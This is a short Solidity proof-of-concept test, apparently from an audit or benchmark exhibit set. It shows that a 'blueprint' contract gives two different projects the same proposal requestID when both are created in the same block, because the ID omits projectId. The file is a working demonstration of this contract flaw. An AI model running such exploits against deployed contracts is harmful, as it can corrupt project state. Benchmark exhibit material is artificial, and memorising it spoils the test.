// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("broken_invariant", 1);

        address user = address(0xBEEF);
        bytes32 p1 = keccak256("project-1");
        bytes32 p2 = keccak256("project-2");
        string memory rec = "eyJ0eXBlIjoiREEifQ==";

        // Two distinct projects, same base64RecParam, same block -> requestID omits projectId
        vm.startPrank(user);
        bytes32 r1 = blueprint.createProjectIDAndProposalRequest(p1, rec, "https://a.example");
        bytes32 r2 = blueprint.createProjectIDAndProposalRequest(p2, rec, "https://b.example");
        vm.stopPrank();

        assertEq(r1, r2, "same-block proposal requestID collision");

        (, bytes32 stored1, ) = blueprint.getProjectInfo(p1);
        (, bytes32 stored2, ) = blueprint.getProjectInfo(p2);
        assertEq(stored1, r1, "project1 requestID");
        assertEq(stored2, r2, "project2 requestID");
        assertEq(stored1, stored2, "projects share colliding requestID");
    }
}
